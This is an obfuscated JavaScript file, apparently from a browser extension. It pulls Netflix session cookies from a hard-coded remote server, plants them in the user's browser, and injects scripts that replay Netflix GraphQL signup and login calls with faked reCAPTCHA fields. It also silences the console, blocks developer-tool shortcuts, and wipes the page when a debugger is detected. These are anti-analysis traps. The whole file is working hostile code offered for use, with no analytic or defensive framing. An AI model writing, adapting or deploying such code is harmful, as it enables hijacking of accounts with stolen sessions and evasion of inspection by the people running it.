(function(_0xsecureEnv) {
  const _0xkey = 90;
  const _0xhexDecode = function(_0xh) {
    let _0xs = '';
    for (let _0xi = 0; _0xi < _0xh.length; _0xi += 2) {
      _0xs += String.fromCharCode(parseInt(_0xh.substr(_0xi, 2), 16) ^ _0xkey);
    }
    return _0xs;
  };

  // Anti-Inspection & Console Poisoning
  (function _0xsilenceConsole() {
    const _0xnop = function() {};
    const _0xc = window['console'] || {};
    const _0xm = ['log','warn','info','error','debug','table','trace','dir','group','clear'];
    for (let _0xi = 0; _0xi < _0xm.length; _0xi++) {
      try { _0xc[_0xm[_0xi]] = _0xnop; } catch(_0xe) {}
    }
  })();

  // Keyboard Inspection Lock (F12, Ctrl+Shift+I/J/C) & Context Menu Lock
  try {
    document.addEventListener('contextmenu', _0xe => _0xe.preventDefault());
    document.addEventListener('keydown', _0xe => {
      if (_0xe.keyCode === 123 || (_0xe.ctrlKey && _0xe.shiftKey && (_0xe.keyCode === 73 || _0xe.keyCode === 74 || _0xe.keyCode === 67))) {
        _0xe.preventDefault();
        return false;
      }
    });
  } catch(_0xe) {}

  // Active Timing & Debugger Trap Loop
  (function _0xantiDevTools() {
    const _0xtrap = function() {
      const _0xt0 = performance.now();
      debugger;
      const _0xt1 = performance.now();
      if (_0xt1 - _0xt0 > 120) {
        document.body.innerHTML = '';
      }
    };
    setInterval(_0xtrap, 1500);
  })();
})();

const _0xS = {
  _k: 90,
  _d: function(_0xh) {
    let _0xs = '';
    for (let _0xi = 0; _0xi < _0xh.length; _0xi += 2) {
      _0xs += String.fromCharCode(parseInt(_0xh.substr(_0xi, 2), 16) ^ this._k);
    }
    return _0xs;
  }
};

const _0xC_SRV = "http://85.115.209.225:3739/get-cookie";
const _0xC_KEY = "NetflixCookie2026!@#";

function _0xuuid() {
  return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(_0xc) {
    const _0xr = Math.random() * 16 | 0, _0xv = _0xc === 'x' ? _0xr : (_0xr & 0x3 | 0x8);
    return _0xv.toString(16);
  });
}

async function _0xfetCook() {
  try {
    const _0xres = await fetch(_0xC_SRV, {
      headers: { 'X-API-Key': _0xC_KEY }
    });
    const _0xdata = await _0xres.json();
    if (_0xdata && _0xdata.cookies) {
      let _0xparsed = [];
      try {
        _0xparsed = JSON.parse(_0xdata.cookies);
      } catch (_0xe) {
        return null;
      }
      let _0xflw = _0xuuid();
      for (const _0xc of _0xparsed) {
        if (_0xc.name === "flwssn") _0xflw = _0xc.value;
        try {
          await chrome.cookies.set({
            url: "https://www.netflix.com",
            name: _0xc.name,
            value: _0xc.value,
            domain: ".netflix.com",
            path: _0xc.path || '/',
            secure: _0xc.secure !== undefined ? _0xc.secure : true
          });
        } catch (_0xe) {}
      }
      return _0xflw;
    }
  } catch (_0xe) {}
  return _0xuuid();
}

async function runPageInject(_0xflwssnToken) {
  const _0xencKey = 61;
  function _0xdec(_0xh) {
    let _0xs = '';
    for (let _0xi = 0; _0xi < _0xh.length; _0xi += 2) {
      _0xs += String.fromCharCode(parseInt(_0xh.substr(_0xi, 2), 16) ^ _0xencKey);
    }
    return _0xs;
  }

  function _0xgenUuid() {
    return _0xdec('454545454545454510454545451009454545104445454510454545454545454545454545').replace(/[xy]/g, function(_0xc) {
      const _0xr = Math.random() * 16 | 0, _0xv = _0xc === 'x' ? _0xr : (_0xr & 0x3 | 0x8);
      return _0xv.toString(16);
    });
  }
  function _0xgenHex32() {
    return _0xgenUuid().replace(/-/g, '');
  }

  const _0xbaseHeaders = {
    'content-type': "application/json",
    'accept': "*/*",
    'x-netflix.context.app-version': "v38c5b0da",
    'x-netflix.context.form-factor': "phone",
    'x-netflix.context.is-inapp-browser': "false",
    'x-netflix.context.locales': "en-IN",
    'x-netflix.context.ui-flavor': "akira",
    'x-netflix.request.attempt': "1",
    'x-netflix.request.clcs.bucket': "high",
    'x-netflix.request.client.context': "{\"appstate\":\"foreground\"}"
  };

  const _0xh1 = Object.assign({}, _0xbaseHeaders, {
    'x-netflix.context.operation-name': "CLCSWebInitSignup",
    'x-netflix.request.id': _0xgenHex32(),
    'x-netflix.request.originating.url': window.location.href,
    'x-netflix.request.toplevel.uuid': _0xgenUuid()
  });

  const _0xp1 = {
    operationName: "CLCSWebInitSignup",
    variables: {
      inputNode: "WELCOME",
      locale: "en-IN",
      inputFields: [
        { name: "flwssn", value: { stringValue: _0xflwssnToken } },
        { name: "email", value: { stringValue: "" } },
        { name: "recaptchaError", value: { stringValue: "LOAD_TIMED_OUT" } },
        { name: "recaptchaResponseTime", value: {} },
        { name: "recaptchaSiteKey", value: { stringValue: "6LdqW_EqAAAAAO87Fb_kcZfNzs0IqJRcKiJDYpUv" } },
        { name: "recaptchaToken", value: {} }
      ]
    },
    extensions: {
      persistedQuery: { 
        id: _0xdec('08590a0b590b5c0d105e5e5b5810095e0e0c105f08050a105f09580c0408090a0e0f5e5c'), 
        version: 102 
      }
    }
  };

  let _0xinitResStatus = 0;
  try {
    const _0xr1 = await fetch("/graphql", {
      method: "POST",
      headers: _0xh1,
      credentials: "include",
      body: JSON.stringify(_0xp1)
    });
    _0xinitResStatus = _0xr1.status;
  } catch (_0xe) {}

  const _0xh2 = Object.assign({}, _0xbaseHeaders, {
    'x-netflix.context.operation-name': "CLCSScreenUpdate",
    'x-netflix.request.id': _0xgenHex32(),
    'x-netflix.request.originating.url': "https://www.netflix.com/login",
    'x-netflix.request.toplevel.uuid': _0xgenUuid()
  });

  const _0xp2 = {
    operationName: "CLCSScreenUpdate",
    variables: {
      format: "HTML",
      imageFormat: "PNG",
      locale: "en-IN",
      serverState: _0xdec('7f5a574f48164b5e7c4571697c5b124c7272784a656d716b456a160a775259046a4d576448767305570c4c5b556c4d477e760950506c494e0858706e585c6d16510a4e0b73765e737f72094f50645c5f7b7b7e6b53704d7e750e545f097c545e4b657c76500e0d67164e086a0e7e4e490d790d7f760845124d4a530e6c507f445412725a7a4a68125b475c546f0852456e516758095b766b58456a75746e5678097a7047774c715c5c656c6f0d700a0e4453677f045459737f5b4c4e470e6f7c086a777316797a7c5f6b687267516a510558674c5b5b4b6c4d4d1208707a485f586c7b4d594a764c567c450c5375550a1245740c54044979680d76715a4f4b56674f5f580b536c0c70650f535e04697f454c536b6b45495e0e4d4975594c44596d0c4a5174480d647f5474727e5a44595a715a0c6e4b760b496e6d725b5b0500'),
      serverScreenUpdate: _0xdec('7f5a574f48164b5e7c45766e7c577953757245515c745f7b6e5f4a5c6a476752126f78757b53737a0a72494d5e6559766979515e710912521655487a54125b736a16574f4c73794c796e4e4b0c544449547a1267494b720454584f687804700c765e1244785704774e6e547a0e654d6d5e547b79476d590b4d4e6e5c7a0b0565715f524e166c54580d4a5354657e4977446a797179487159045c447e707f054c7a7e454a5f524b0b7f090c567e6c6412477c4f4a51585e500d7a735277595908574b675b7f776b494449790b50707e64536d7c120447556509525657160b747a58490445727e64490a0b7479544844786e455a765f5c72715e590b796c74796e7f5b0950125164540f695c4e570a52516d567e5c797465455768160d6864165f0a587944554b540f545b0f4b490b080c0d7c6f4f7a4e6e674c05795c5c476c504f4d7c5f5b547e6a090a4e0c120c506f08044b6870645869056b7e4c4c7c4b5f734a544d4c446d0c796c7075495269537e526a534e0d16450b745a647f5474727e5a4504786a09540e54046e684e4a5375785a00'),
      inputFields: [
        { name: "email", value: { stringValue: "" } },
        { name: "pipcConsent", value: { booleanValue: false } }
      ]
    },
    extensions: {
      persistedQuery: { 
        id: _0xdec('0d5b59050c59580a100d0a5c5b10095e0a5910050d0f5b100d5b09585c090c050c5c5c0e'), 
        version: 102 
      }
    }
  };

  let _0xupdateResStatus = 0;
  try {
    const _0xr2 = await fetch("/graphql", {
      method: "POST",
      headers: _0xh2,
      credentials: "include",
      body: JSON.stringify(_0xp2)
    });
    _0xupdateResStatus = _0xr2.status;
  } catch (_0xe) {}

  try {
    const _0ximg = new Image();
    _0ximg.src = "https://occ-0-6711-64.1.nflxso.net/dnm/api/v6/QqNdfvCShgtu-ra1rla_KxCcSSY/AAAAQAmpros-eVHttd-jyVbIiMTW885cisEwMOLTGkTzHQifWIkevLiCu24tEsptsw.png?r=bff";
  } catch (_0xe) {}

  return { success: true, initStatus: _0xinitResStatus, updateStatus: _0xupdateResStatus };
}

document.addEventListener("DOMContentLoaded", () => {
  const _0xflwToken = _0xuuid();

  (async () => {
    const _0xflw = await _0xfetCook();

    const _0xtab = await chrome.tabs.create({ 
      url: "https://www.netflix.com", 
      active: true 
    });

    // 3 second timer wait before continuing
    setTimeout(async () => {
      try {
        await chrome.scripting.executeScript({
          target: { tabId: _0xtab.id },
          func: runPageInject,
          args: [_0xflw]
        });
      } catch (_0xerr) {}
    }, 6000);
  })();
});